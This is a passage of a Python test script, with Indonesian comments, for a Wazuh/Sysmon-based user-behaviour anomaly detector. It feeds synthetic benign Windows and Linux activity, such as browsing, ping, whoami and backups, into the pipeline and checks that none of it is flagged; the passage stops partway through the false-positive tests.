"""
Automated Quality Gate Verification v3.0:
- Validasi sintaks Python, XML Sysmon/Wazuh, & config/ueba_rules.json (Palantir ADS metadata + 2D Gating)
- Suite A: 11 skenario normal Windows & Linux v3.0 (FPR wajib = 0.0%, 0/11, termasuk FP-09, FP-10, & FP-11 Privileged_Staff lembur)
- Suite B: 9 skenario serangan nyata Windows & Linux v3.0 (TPR wajib = 100.0%, 9/9, termasuk TP-08 & TP-09 Kill-Chain)
- Suite C: Zero-Regression Windows v2.5 (16F) presets + Linux 18F normal vs serangan
- Suite D: Approve & Learn Feedback Loop (AL-01 s/d AL-08, ETag/304 collector sync, RBAC, Anti-Poisoning, Atomic Cleanup)
- Tahap 4B: Dual-Pipeline 18F MATURE + Allowlist Hook, JSD Divergence & DRIFT_DETECTED, HITL Re-Profile, & Kontrak Frontend/Netlify
"""

import json
import os
import py_compile
import sys
import tempfile
import xml.etree.ElementTree as ET
from datetime import datetime, timezone, timedelta
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

ROOT_DIR = Path(__file__).resolve().parents[1]
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from backend.baseline_lifecycle import evaluate_sanitization_gate, update_baseline_lifecycle
from backend.database import (
    delete_agent_user_safely,
    ensure_seeded,
    fetch_agents,
    fetch_users_profiles,
    get_agent_user_deletion_preview,
    get_connection,
    get_user_profile_baseline,
    init_db,
    insert_alert_record,
    save_evaluation_record,
    upsert_agent,
)
from backend.inference_engine import UEBAInferenceEngine
from backend.llm_explainer import _build_deterministic_fallback, _summarize_llm_error
from backend.mitre_mapper import map_forensic_to_mitre
from backend.playbook_recommender import build_response_playbook
from backend.rules_registry import rules_registry
from backend.schemas import EvaluateRequest, LinuxFeaturesInput, WindowsFeaturesInput, WindowsV3FeaturesInput
from backend.telegram_service import format_critical_alert_message
from collector.collector_wazuh import CrossOSCollector, normalize_linux_user, normalize_win_user

WITA_TZ = timezone(timedelta(hours=8))


def _ts(hour: int = 10, minute: int = 15, second: int = 0) -> str:
    return datetime(2026, 12, 11, hour, minute, second, tzinfo=WITA_TZ).strftime("%Y-%m-%dT%H:%M:%S.000+0800")


def _win_rec(
    eid: str,
    eventdata: Dict[str, Any],
    *,
    channel: str = "Microsoft-Windows-Sysmon/Operational",
    rule_id: str = "92004",
    keywords: str = "",
    agent_id: str = "WIN-NEW-02",
    hour: int = 10,
    minute: int = 15,
    second: int = 0,
    security_uid: str = "",
) -> Dict[str, Any]:
    sys_meta: Dict[str, Any] = {
        "eventID": str(eid),
        "channel": channel,
    }
    if keywords:
        sys_meta["keywords"] = keywords
    if security_uid:
        sys_meta["securityUserID"] = security_uid
    return {
        "timestamp": _ts(hour=hour, minute=minute, second=second),
        "agent": {"id": "003", "name": agent_id},
        "rule": {"id": str(rule_id), "level": 5},
        "data": {"win": {"system": sys_meta, "eventdata": eventdata}},
    }


def _linux_exec_rec(
    cmd_line: str,
    exe: str,
    *,
    auid: str = "1001",
    audit_key: str = "ueba_exec",
    rule_id: str = "80792",
    agent_id: str = "LIN-AZURE-01",
    hour: int = 10,
    minute: int = 20,
    second: int = 0,
) -> Dict[str, Any]:
    argv = cmd_line.split()
    execve_dict = {f"a{i}": tok for i, tok in enumerate(argv)}
    return {
        "timestamp": _ts(hour=hour, minute=minute, second=second),
        "agent": {"id": "001", "name": agent_id},
        "rule": {"id": str(rule_id), "level": 5},
        "decoder": {"name": "auditd"},
        "location": "/var/log/audit/audit.log",
        "data": {
            "audit": {
                "auid": str(auid),
                "key": audit_key,
                "exe": exe,
                "execve": execve_dict,
                "command": Path(exe).name,
            }
        },
        "full_log": f'type=EXECVE msg=audit(1797000000.100:101): key="{audit_key}" auid={auid} {cmd_line}',
    }


def _evaluate_collector_records(
    engine: UEBAInferenceEngine,
    records: List[Dict[str, Any]],
    *,
    os_type: str = "windows",
    agent_id: str = "WIN-NEW-02",
    user_id: str = "user_01",
    pre_known_processes: Optional[List[str]] = None,
) -> Dict[str, Any]:
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmpdir:
        state_path = Path(tmpdir) / "collector_state.json"
        collector = CrossOSCollector(state_path=state_path)
        entity_key = f"{agent_id}::{os_type}::{user_id}"
        prof = collector._get_entity_profile(entity_key, os_type)
        if pre_known_processes is not None:
            prof["known_processes"] = list(pre_known_processes)
            prof["windows_processed"] = 1

        for idx, rec in enumerate(records):
            collector.ingest_line(json.dumps(rec))

        buckets = [
            b for b in collector.open_buckets.values()
            if b.agent_id == agent_id and b.os_type == os_type and b.user_id == user_id
        ]
        if not buckets:
            # Jika seluruh event tersaring noise sebelum menyentuh bucket (mis. HID mouse / localhost 4648 / OneDrive EID 13)
            return {
                "bucket": None,
                "features": {},
                "score": 0.0,
                "severity": "NORMAL",
                "mitre_ids": [],
                "is_quarantined": False,
                "quarantine_reasons": [],
                "known_processes_after": list(prof.get("known_processes", [])),
                "filtered_completely": True,
            }

        bucket = buckets[-1]
        payload, new_vocab = collector.build_evaluate_payload(bucket)
        # Validasi kontrak skema Pydantic 18F agar 100% kompatibel dengan schemas.py
        if os_type == "windows":
            validated = WindowsV3FeaturesInput(**payload["features"])
        else:
            validated = LinuxFeaturesInput(**payload["features"])
        features_dict = validated.model_dump()
        forensic_dict, _ = rules_registry.scrub_forensic_evidence(payload["forensic_evidence"])
        profile_baseline = payload["profile_baseline"]

        prelim_mitre = map_forensic_to_mitre(forensic_dict, features_dict, "", os_type=os_type)
        if os_type == "windows":
            pred = engine.evaluate_windows_v3_profiling(
                features_dict=features_dict,
                profile_baseline=profile_baseline,
                mitre_techniques=prelim_mitre,
                forensic_evidence=forensic_dict,
            )
        else:
            pred = engine.evaluate_linux_profiling(
                features_dict=features_dict,
                profile_baseline=profile_baseline,
                mitre_techniques=prelim_mitre,
                forensic_evidence=forensic_dict,
            )

        ens_sev = pred["hybrid_ensemble"]["severity"]
        ens_score = float(pred["hybrid_ensemble"]["combined_risk_score"])
        xgb_score = float(pred["xgboost"]["risk_score"])
        mitre_techniques = map_forensic_to_mitre(forensic_dict, features_dict, ens_sev, os_type=os_type)
        is_quarantined, q_reasons = evaluate_sanitization_gate(
            ensemble_score=ens_score,
            xgb_score=xgb_score,
            severity_level=ens_sev,
            mitre_techniques=mitre_techniques,
            forensic_dict=forensic_dict,
            features_dict=features_dict,
        )
        collector._update_entity_profile_after_finalize(bucket, new_vocab, is_clean=not is_quarantined)
        updated_prof = collector._get_entity_profile(entity_key, os_type)

        return {
            "bucket": bucket,
            "features": features_dict,
            "forensic": forensic_dict,
            "score": ens_score,
            "severity": ens_sev,
            "mitre_ids": [m["technique_id"] for m in mitre_techniques],
            "is_quarantined": is_quarantined,
            "quarantine_reasons": q_reasons,
            "known_processes_after": list(updated_prof.get("known_processes", [])),
            "filtered_completely": False,
        }


def run_syntax_and_config_checks() -> List[Tuple[str, bool, str]]:
    results: List[Tuple[str, bool, str]] = []

    py_files = [
        ROOT_DIR / "collector" / "collector_wazuh.py",
        ROOT_DIR / "backend" / "mitre_mapper.py",
        ROOT_DIR / "backend" / "baseline_lifecycle.py",
        ROOT_DIR / "backend" / "inference_engine.py",
        ROOT_DIR / "backend" / "llm_explainer.py",
        ROOT_DIR / "backend" / "playbook_recommender.py",
        ROOT_DIR / "backend" / "rules_registry.py",
        ROOT_DIR / "backend" / "telegram_service.py",
        ROOT_DIR / "backend" / "database.py",
        ROOT_DIR / "backend" / "auth_service.py",
        ROOT_DIR / "backend" / "security.py",
        ROOT_DIR / "backend" / "approve_learn_service.py",
        ROOT_DIR / "backend" / "dataset_export_service.py",
        ROOT_DIR / "backend" / "schemas.py",
        ROOT_DIR / "backend" / "main.py",
    ]
    for pf in py_files:
        try:
            py_compile.compile(str(pf), doraise=True)
            results.append((f"py_compile:{pf.name}", True, "OK"))
        except Exception as exc:
            results.append((f"py_compile:{pf.name}", False, str(exc)))

    sysmon_path = ROOT_DIR / "infra" / "windows_agent" / "sysmon_ueba_v3.xml"
    try:
        sysmon_root = ET.parse(sysmon_path).getroot()
        group_names = [rg.attrib.get("name", "") for rg in sysmon_root.findall(".//RuleGroup")]
        dup_groups = [n for n in set(group_names) if group_names.count(n) > 1]
        has_updater_excl = "UEBA_RegistryValueSet_ExcludeBenignUpdaters" in group_names
        ok = (not dup_groups) and has_updater_excl
        results.append((
            "xml:sysmon_ueba_v3.xml",
            ok,
            f"groups={len(group_names)}, dups={dup_groups}, has_updater_excl={has_updater_excl}",
        ))
    except Exception as exc:
        results.append(("xml:sysmon_ueba_v3.xml", False, str(exc)))

    win_conf_path = ROOT_DIR / "infra" / "wazuh_manager" / "windows_agent.conf"
    try:
        conf_text = win_conf_path.read_text(encoding="utf-8")
        conf_root = ET.fromstring(f"<root>{conf_text}</root>")
        localfiles = len(conf_root.findall(".//localfile"))
        ok = all(tok in conf_text for tok in ("6416", "EventID=15", "4104")) and localfiles >= 4
        results.append(("xml:windows_agent.conf", ok, f"localfiles={localfiles}, channels=Security/Sysmon/PS4104"))
    except Exception as exc:
        results.append(("xml:windows_agent.conf", False, str(exc)))

    try:
        meta = rules_registry.load(force=True)
        win_v3_tiers = rules_registry.get_os_feature_tiers("windows_v3")
        lin_tiers = rules_registry.get_os_feature_tiers("linux")
        win_v25_tiers = rules_registry.get_os_feature_tiers("windows")
        win_rules = rules_registry.get_mitre_rules("windows")
        lin_rules = rules_registry.get_mitre_rules("linux")
        all_have_ads = all(
            all(k in r for k in ("data_sources", "falsepositives", "blind_spots"))
            for r in (win_rules + lin_rules)
        )
        ok_tiers = (
            "unseen_process_count" in win_v3_tiers["contextual_amplifier"]
            and "unique_targets" in win_v3_tiers["contextual_amplifier"]
            and "unseen_process_count" not in win_v3_tiers["high_impact"]
            and "unseen_command_count" in lin_tiers["contextual_amplifier"]
            and "unique_targets" in lin_tiers["contextual_amplifier"]
            and "unseen_command_count" not in lin_tiers["high_impact"]
            and "admin_action_count" in win_v25_tiers["high_impact"]
        )
        eval_metrics = json.loads((ROOT_DIR / "artifacts" / "evaluation_metrics.json").read_text(encoding="utf-8"))
        metrics_ok = (
            abs(float(eval_metrics["overall_test_comparison"]["hybrid_ensemble"]["f1_score"]) - 0.9091) < 1e-4
        )
        ok = all_have_ads and ok_tiers and metrics_ok and bool(meta.get("rules_sha256"))
        results.append((
            "rules_registry.load(force=True)",
            ok,
            f"ver={meta.get('version')}, win_rules={len(win_rules)}, lin_rules={len(lin_rules)}, ads_metadata={all_have_ads}, 2d_tiers={ok_tiers}, v25_metrics_intact={metrics_ok}",
        ))
    except Exception as exc:
        results.append(("rules_registry.load(force=True)", False, str(exc)))

    return results


def run_suite_a(engine: UEBAInferenceEngine) -> List[Dict[str, Any]]:
    cases = []

    # FP-01: GUI apps + browser + non-browser EID 3 connections
    fp01_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "commandLine": '"chrome.exe" https://www.youtube.com'}, second=5),
        _win_rec("3", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "destinationIp": "142.250.199.78"}, second=6),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Users\\user_01\\AppData\\Local\\Programs\\Canva\\Canva.exe", "commandLine": '"Canva.exe"'}, second=10),
        _win_rec("3", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Users\\user_01\\AppData\\Local\\Programs\\Canva\\Canva.exe", "destinationIp": "104.16.120.45"}, second=11),
        _win_rec("3", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Program Files\\WindowsApps\\WhatsApp\\WhatsApp.exe", "destinationIp": "157.240.13.54"}, second=15),
        _win_rec("3", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Users\\user_01\\AppData\\Roaming\\Zoom\\bin\\Zoom.exe", "destinationIp": "170.114.52.2"}, second=20),
        _win_rec("3", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Program Files\\Microsoft\\Teams\\Teams.exe", "destinationIp": "52.113.194.132"}, second=25),
    ]
    res01 = _evaluate_collector_records(engine, fp01_events, user_id="user_01")
    cases.append(("FP-01", "GUI + Browser + Non-RISKY EID 3 (Chrome/Canva/WA/Zoom/Teams)", res01, res01["severity"] == "NORMAL" and res01["score"] < 65.0 and not res01["mitre_ids"] and not res01["is_quarantined"]))

    # FP-02: cmd.exe polos + ping + ipconfig + mkdir arsip
    fp02_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Windows\\System32\\cmd.exe", "commandLine": "C:\\Windows\\System32\\cmd.exe"}, second=5),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\PING.EXE", "commandLine": "ping 8.8.8.8"}, second=8),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\ipconfig.exe", "commandLine": "ipconfig"}, second=12),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\cmd.exe", "commandLine": "cmd.exe /c mkdir C:\\UEBA-Lab\\Personal\\user_01\\arsip"}, second=16),
    ]
    res02 = _evaluate_collector_records(engine, fp02_events, user_id="user_01")
    cases.append(("FP-02", "cmd.exe polos + ping + ipconfig + mkdir arsip", res02, res02["severity"] == "NORMAL" and res02["score"] < 65.0 and not res02["mitre_ids"] and not res02["is_quarantined"] and res02["features"].get("recon_or_admin_cmd_count", 0) == 0))

    # FP-03: PowerShell normal Out-File -Encoding UTF8 (EID 1 & EID 4104)
    fp03_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "commandLine": 'powershell.exe -Command "Get-Content notes.txt | Out-File -Encoding UTF8 out.txt"'}, second=5),
        _win_rec("4104", {"scriptBlockText": "Get-Content notes.txt | Out-File -Encoding UTF8 out.txt", "path": "C:\\UEBA-Lab\\Personal\\user_01\\script.ps1"}, channel="Microsoft-Windows-PowerShell/Operational", rule_id="92100", second=6),
    ]
    res03 = _evaluate_collector_records(engine, fp03_events, user_id="user_01")
    cases.append(("FP-03", "PowerShell Out-File -Encoding UTF8 (no -enc substring FP)", res03, res03["severity"] == "NORMAL" and res03["score"] < 65.0 and not res03["mitre_ids"] and not res03["is_quarantined"]))

    # FP-04: 1x wrong password (EID 4625 / rule 60122)
    fp04_events = [
        _win_rec("4625", {"targetUserName": "user_01", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60122", second=5),
    ]
    res04 = _evaluate_collector_records(engine, fp04_events, user_id="user_01")
    cases.append(("FP-04", "1x Failed Logon EID 4625 / Rule 60122 (typo sandi)", res04, res04["severity"] == "NORMAL" and res04["score"] < 65.0 and not res04["mitre_ids"] and not res04["is_quarantined"]))

    # FP-05: Edge download .zip MOTW EID 15 to Downloads
    fp05_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("15", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "targetFilename": "C:\\Users\\user_01\\Downloads\\Laporan_Klien.zip:Zone.Identifier", "contents": "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://portal.klien.co.id/files/Laporan_Klien.zip"}, second=10),
    ]
    res05 = _evaluate_collector_records(engine, fp05_events, user_id="user_01")
    cases.append(("FP-05", "Download Laporan_Klien.zip via Edge (MOTW EID 15)", res05, res05["severity"] == "NORMAL" and res05["score"] < 65.0 and not res05["mitre_ids"] and not res05["is_quarantined"]))

    # FP-06: USB HID mouse (rejected) + USB flashdisk without staging/denied access
    fp06_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("6416", {"deviceId": "USB\\VID_046D&PID_C52B\\6&1234ABCD&0", "deviceDescription": "Logitech USB Input Device (Mouse)", "className": "USB"}, channel="Security", rule_id="60190", second=5),
        _win_rec("6416", {"deviceId": "USBSTOR\\Disk&Ven_SanDisk&Prod_Ultra\\4C5300010508", "deviceDescription": "SanDisk Ultra USB Device", "className": "DiskDrive"}, channel="Security", rule_id="60190", second=10),
    ]
    res06 = _evaluate_collector_records(engine, fp06_events, user_id="user_01")
    mouse_filtered = not any("046d" in str(t).lower() for t in res06["bucket"].targets)
    cases.append(("FP-06", "USB Mouse (filtered) + Flashdisk USBSTOR tanpa staging", res06, mouse_filtered and res06["severity"] == "NORMAL" and res06["score"] < 65.0 and not res06["mitre_ids"] and not res06["is_quarantined"]))

    # FP-07: EID 4648 ke localhost/WIN-NEW-02 & EID 13 updater OneDrive di Program Files
    fp07_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("4648", {"subjectUserName": "user_01", "targetUserName": "user_01", "targetServerName": "localhost", "processName": "C:\\Windows\\System32\\svchost.exe"}, channel="Security", rule_id="60115", second=5),
        _win_rec("4648", {"subjectUserName": "user_01", "targetUserName": "user_01", "targetServerName": "WIN-NEW-02", "processName": "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe"}, channel="Security", rule_id="60115", second=6),
        _win_rec("13", {"user": "WIN-NEW-02\\user_01", "image": "C:\\Program Files\\Microsoft OneDrive\\OneDriveSetup.exe", "targetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive"}, second=10),
    ]
    res07 = _evaluate_collector_records(engine, fp07_events, user_id="user_01")
    no_fp07_hi = (
        res07["features"].get("remote_or_explicit_logon_count", 0) == 0
        and res07["features"].get("persistence_or_account_mod_count", 0) == 0
    )
    cases.append(("FP-07", "EID 4648 lokal + EID 13 OneDriveSetup Program Files", res07, no_fp07_hi and res07["severity"] == "NORMAL" and res07["score"] < 65.0 and not res07["mitre_ids"] and not res07["is_quarantined"]))

    # FP-08: 5 aplikasi GUI baru dalam 1 window -> unseen_process_count = 5 -> tetap NORMAL & dipelajari
    fp08_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Users\\user_01\\AppData\\Local\\Programs\\Canva\\Canva.exe", "commandLine": '"Canva.exe"'}, second=5),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "commandLine": '"EXCEL.EXE" Laporan.xlsx'}, second=10),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "commandLine": '"WINWORD.EXE" Memo.docx'}, second=15),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Users\\user_01\\AppData\\Roaming\\Spotify\\Spotify.exe", "commandLine": '"Spotify.exe"'}, second=20),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Program Files\\Microsoft\\Teams\\Teams.exe", "commandLine": '"Teams.exe"'}, second=25),
    ]
    res08 = _evaluate_collector_records(
        engine,
        fp08_events,
        user_id="user_01",
        pre_known_processes=["explorer.exe", "notepad.exe"],
    )
    learned_all_5 = all(
        p in res08["known_processes_after"]
        for p in ("canva.exe", "excel.exe", "winword.exe", "spotify.exe", "teams.exe")
    )
    cases.append((
        "FP-08",
        "5 aplikasi GUI baru (unseen_process_count=5) -> NORMAL & dipelajari",
        res08,
        res08["features"].get("unseen_process_count") == 5
        and res08["severity"] == "NORMAL"
        and res08["score"] < 65.0
        and not res08["mitre_ids"]
        and not res08["is_quarantined"]
        and learned_all_5,
    ))

    # FP-09: Windows 18F whoami polos 1x di terminal normal tanpa argumen enumerasi & 0 fitur High-Impact lain
    fp09_events = [
        _win_rec("4624", {"targetUserName": "user_01", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Windows\\System32\\cmd.exe", "commandLine": "cmd.exe"}, second=4),
        _win_rec("1", {"user": "WIN-NEW-02\\user_01", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\whoami.exe", "commandLine": "whoami"}, second=8),
    ]
    res09 = _evaluate_collector_records(engine, fp09_events, user_id="user_01")
    cases.append((
        "FP-09",
        "Windows 18F whoami polos 1x berdiri sendiri (tanpa /all -> no T1087 FP)",
        res09,
        res09["features"].get("recon_or_admin_cmd_count") == 1
        and res09["severity"] == "NORMAL"
        and res09["score"] < 65.0
        and not res09["mitre_ids"]
        and not res09["is_quarantined"],
    ))

    # FP-10: Linux 18F lin_user02 pemeliharaan rutin (uptime/free/df/ps/ip a/sudo systemctl/tar backup) + id/whoami polos 1x
    fp10_events = [
        _linux_exec_rec("uptime", "/usr/bin/uptime", auid="1002", second=1),
        _linux_exec_rec("free -m", "/usr/bin/free", auid="1002", second=3),
        _linux_exec_rec("df -h", "/usr/bin/df", auid="1002", second=5),
        _linux_exec_rec("ps -eo pid,user,%mem,comm --sort=-%mem", "/usr/bin/ps", auid="1002", second=7),
        _linux_exec_rec("ip a", "/usr/sbin/ip", auid="1002", second=9),
        _linux_exec_rec("sudo systemctl status ssh --no-pager", "/usr/bin/sudo", auid="1002", second=12),
        _linux_exec_rec("tar -czf /home/lin_user02/backups/ops_2026-12-16.tar.gz -C /home/lin_user02/ops notes/", "/usr/bin/tar", auid="1002", second=15),
        _linux_exec_rec("id", "/usr/bin/id", auid="1002", second=18),
    ]
    res10 = _evaluate_collector_records(engine, fp10_events, os_type="linux", agent_id="LIN-AZURE-01", user_id="lin_user02")
    cases.append((
        "FP-10",
        "Linux 18F lin_user02 pemeliharaan rutin + dual-use diagnostik + id polos 1x",
        res10,
        res10["severity"] == "NORMAL"
        and res10["score"] < 65.0
        and not res10["mitre_ids"]
        and not res10["is_quarantined"],
    ))

    # FP-11: Windows 18F user_03 (Privileged_Staff) aktivitas rutin jam lembur + saring --session-worker
    fp11_events: List[Dict[str, Any]] = [
        # Session harness internal OpenSSH (wajib tersaring bersih oleh collector)
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-02\\user_03",
                "parentImage": "C:\\Windows\\System32\\OpenSSH\\sshd.exe",
                "image": "C:\\Windows\\System32\\cmd.exe",
                "commandLine": '"c:\\windows\\system32\\cmd.exe" /c ""C:\\Program Files\\Python313\\python.exe" "C:\\UEBA-Lab\\Scripts\\ueba_windows_daemon.py" --session-worker"',
            },
            rule_id="92032",
            hour=18,
            minute=39,
            second=1,
        ),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-02\\user_03",
                "parentImage": "C:\\Windows\\System32\\cmd.exe",
                "image": "C:\\Program Files\\Python313\\python.exe",
                "commandLine": '"C:\\Program Files\\Python313\\python.exe" "C:\\UEBA-Lab\\Scripts\\ueba_windows_daemon.py" --session-worker',
            },
            rule_id="92004",
            hour=18,
            minute=39,
            second=2,
        ),
        # 22 event rutin user_03 (~18:39-18:40 WITA -> avg_hour ~ 18.66, off_hours_events = 22)
        _win_rec("4624", {"targetUserName": "user_03", "logonType": "3", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", hour=18, minute=39, second=4),
        _win_rec("4672", {"targetUserName": "user_03"}, channel="Security", rule_id="60119", hour=18, minute=39, second=5),
        _win_rec("4672", {"targetUserName": "user_03"}, channel="Security", rule_id="60119", hour=18, minute=39, second=6),
    ]
    for i in range(2):
        fp11_events.append(
            _win_rec(
                "1",
                {
                    "user": "WIN-NEW-02\\user_03",
                    "parentImage": "C:\\Windows\\System32\\cmd.exe",
                    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "commandLine": "powershell.exe -NoProfile -File C:\\UEBA-Lab\\Scripts\\priv_ops_audit.ps1",
                },
                rule_id="92032",
                hour=18,
                minute=39,
                second=10 + i * 5,
            )
        )
    for i, svc in enumerate(["WazuhSvc", "EventLog", "WinDefend"]):
        fp11_events.append(
            _win_rec(
                "1",
                {
                    "user": "WIN-NEW-02\\user_03",
                    "parentImage": "C:\\Windows\\System32\\cmd.exe",
                    "image": "C:\\Windows\\System32\\sc.exe",
                    "commandLine": f"sc.exe query {svc}",
                },
                hour=18,
                minute=39,
                second=20 + i * 4,
            )
        )
    for i in range(5):
        fp11_events.append(
            _win_rec(
                "1",
                {
                    "user": "WIN-NEW-02\\user_03",
                    "parentImage": "C:\\Windows\\System32\\cmd.exe",
                    "image": "C:\\Windows\\System32\\robocopy.exe",
                    "commandLine": f"robocopy.exe C:\\UEBA-Lab\\Shared\\OpsLogs_{i} C:\\UEBA-Lab\\Backup\\OpsLogs_{i} /E",
                },
                hour=18,
                minute=39,
                second=35 + i * 4,
            )
        )
    for i in range(4):
        fp11_events.append(
            _win_rec(
                "1",
                {
                    "user": "WIN-NEW-02\\user_03",
                    "parentImage": "C:\\Windows\\System32\\cmd.exe",
                    "image": "C:\\Windows\\System32\\fc.exe",
                    "commandLine": f"fc.exe C:\\UEBA-Lab\\Personal\\user_03\\log_{i}.txt C:\\UEBA-Lab\\Backup\\log_{i}.txt",
                },
                hour=18,
                minute=40,
                second=5 + i * 4,
            )
        )
    for i in range(5):
        img = "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" if i < 3 else "C:\\Windows\\System32\\notepad.exe"
        fp11_events.append(
            _win_rec(
                "1",
                {
                    "user": "WIN-NEW-02\\user_03",
                    "parentImage": "C:\\Windows\\explorer.exe",
                    "image": img,
                    "commandLine": f'"{img}" C:\\UEBA-Lab\\Personal\\user_03\\report_{i}.txt',
                },
                hour=18,
                minute=40,
                second=25 + i * 5,
            )
        )
    res11 = _evaluate_collector_records(
        engine,
        fp11_events,
        user_id="user_03",
        pre_known_processes=["powershell.exe", "sc.exe", "robocopy.exe", "fc.exe", "msedge.exe", "notepad.exe"],
    )
    sample_corpus_11 = " ".join(res11.get("forensic", {}).get("sample_command_lines", [])).lower()
    procs_after_11 = set(res11.get("known_processes_after", []))
    fp11_ok = (
        res11["features"].get("total_events") == 22
        and res11["features"].get("off_hours_events") == 22
        and res11["features"].get("privileged_logon_count") == 2
        and res11["features"].get("recon_or_admin_cmd_count") == 5
        and abs(float(res11["features"].get("admin_cmd_ratio", 0.0)) - 0.2273) < 0.002
        and "--session-worker" not in sample_corpus_11
        and "ueba_windows_daemon.py" not in sample_corpus_11
        and "priv_ops_audit.ps1" in sample_corpus_11
        and "sc.exe" in sample_corpus_11
        and {"robocopy.exe", "fc.exe", "sc.exe", "powershell.exe"}.issubset(procs_after_11)
        and res11["severity"] == "NORMAL"
        and res11["score"] < 65.0
        and not res11["mitre_ids"]
        and not res11["is_quarantined"]
    )
    cases.append((
        "FP-11",
        "Windows 18F user_03 (Privileged_Staff) lembur rutin + filter --session-worker",
        res11,
        fp11_ok,
    ))

    # FP-12: Alert #363/#362/#364 regression - angka handle 19-20 digit Edge (4798/4732/4698) + rule 67027 -> 0 MITRE FP
    fp12_feats = WindowsV3FeaturesInput(
        total_events=10,
        logon_count=0,
        privileged_logon_count=0,
        failed_logon_count=0,
        off_hours_events=0,
        is_weekend=0,
        avg_hour=11.1,
        unique_processes=5,
        unique_targets=2,
        recon_or_admin_cmd_count=0,
        object_access_denied_count=0,
        archive_or_nonbrowser_net_count=0,
        remote_or_explicit_logon_count=0,
        persistence_or_account_mod_count=0,
        encoded_or_lolbin_count=0,
        unseen_process_count=0,
    ).model_dump()
    fp12_fe = {
        "sample_command_lines": [
            (
                "msedge.exe --type=utility "
                "--field-trial-handle=2240,i,8633479875380617443,12286408472065170767,262144 "
                "--pseudonymization-salt-handle=2252,i,5625473279973088456,4118469800190784649,4"
            )
        ],
        "triggered_wazuh_rules": ["67027"],
    }
    fp12_prelim = map_forensic_to_mitre(fp12_fe, fp12_feats, "", os_type="windows")
    fp12_pred = engine.evaluate_windows_v3_profiling(
        fp12_feats,
        "General_Staff",
        mitre_techniques=fp12_prelim,
        forensic_evidence=fp12_fe,
    )
    fp12_score = float(fp12_pred["hybrid_ensemble"]["combined_risk_score"])
    fp12_sev = fp12_pred["hybrid_ensemble"]["severity"]
    fp12_mitre = map_forensic_to_mitre(fp12_fe, fp12_feats, fp12_sev, os_type="windows")
    fp12_q, _ = evaluate_sanitization_gate(
        fp12_score,
        float(fp12_pred["xgboost"]["risk_score"]),
        fp12_sev,
        fp12_mitre,
        fp12_fe,
        features_dict=fp12_feats,
    )
    res12 = {
        "score": fp12_score,
        "severity": fp12_sev,
